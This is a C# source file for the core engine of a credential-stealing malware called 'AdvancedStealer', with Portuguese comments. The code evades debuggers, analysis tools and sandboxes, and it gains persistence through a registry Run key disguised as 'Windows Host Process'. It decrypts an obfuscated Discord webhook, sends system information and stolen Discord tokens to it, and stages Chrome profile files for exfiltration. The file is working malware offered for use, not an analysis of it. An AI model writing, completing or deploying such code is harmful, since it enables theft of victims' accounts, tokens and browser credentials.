using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Threading.Tasks;
using Microsoft.Win32;
using AdvancedStealer.Modules;
using AdvancedStealer.Utils;

namespace AdvancedStealer.Core
{
    public class Engine
    {
        // Importação nativa para detectar Debuggers (Anti-Analysis)
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        private static extern bool IsDebuggerPresent();

        // Webhook ofuscado via XOR (Exemplo: "https://discord.com/api/webhooks/...")
        // Você deve gerar esses bytes usando Obfuscator.Encrypt("sua_url")
        private readonly byte[] _encryptedWebhook = new byte[] { 0x12, 0x45, 0x67, 0x21, 0x09 }; 

        public async Task Run()
        {
            // 1. Anti-Analysis: Verifica se há debugger ou ferramentas de análise
            if (IsDebuggerPresent() || DetectAnalysisTools())
            {
                Environment.Exit(0);
            }

            // 2. Sleep Obfuscation: Loop de cálculo pesado
            // Sandboxes costumam pular Thread.Sleep, mas não conseguem pular cálculos reais
            long dummy = 0;
            for (int i = 0; i < 200000000; i++)
            {
                dummy += i;
            }

            // 3. Persistência Silenciosa
            EnsurePersistence();

            // 4. Inicialização de Módulos
            string webhookUrl = Obfuscator.Decrypt(_encryptedWebhook);
            WebhookClient web = new WebhookClient(webhookUrl);
            SystemExtractor sys = new SystemExtractor();
            DiscordExtractor disc = new DiscordExtractor();
            ChromiumExtractor chrom = new ChromiumExtractor();

            // 5. Execução da Extração
            await Task.Run(() => 
            {
                // Envio de Info do Sistema
                web.SendEmbed("🖥️ System Report", sys.GetFullReport());

                // Extração de Tokens do Discord
                var tokens = disc.ExtractTokens();
                if (tokens.Count > 0)
                {
                    string tokenList = string.Join("\n", tokens);
                    web.SendEmbed("🔑 Discord Tokens", tokenList);
                }

                // Extração de Navegadores (Chrome)
                string chromePath = System.IO.Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Google\Chrome\User Data");
                var files = chrom.PrepareExfiltration("Chrome", chromePath);
                
                if (files.Count > 0)
                {
                    string fileList = string.Join("\n", files);
                    web.SendEmbed("📦 Chromium Files Ready", $"Files prepared in %TEMP%:\n{fileList}");
                }
            });
        }

        private void EnsurePersistence()
        {
            try
            {
                // Nome camuflado para não levantar suspeitas no Gerenciador de Tarefas
                string appName = "Windows Host Process"; 
                string appPath = System.Reflection.Assembly.GetExecutingAssembly().Location;
                
                RegistryKey rk = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true);
                if (rk != null)
                {
                    rk.SetValue(appName, appPath);
                }
            }
            catch { }
        }

        private bool DetectAnalysisTools()
        {
            // Lista de processos comuns em máquinas de análise/VMs
            string[] tools = { "wireshark", "processhacker", "x64dbg", "dnspy", "vmtoolsd", "vboxservice" };
            foreach (var p in Process.GetProcesses())
            {
                foreach (var tool in tools)
                {
                    if (p.ProcessName.ToLower().Contains(tool)) return true;
                }
            }
            return false;
        }
    }
}
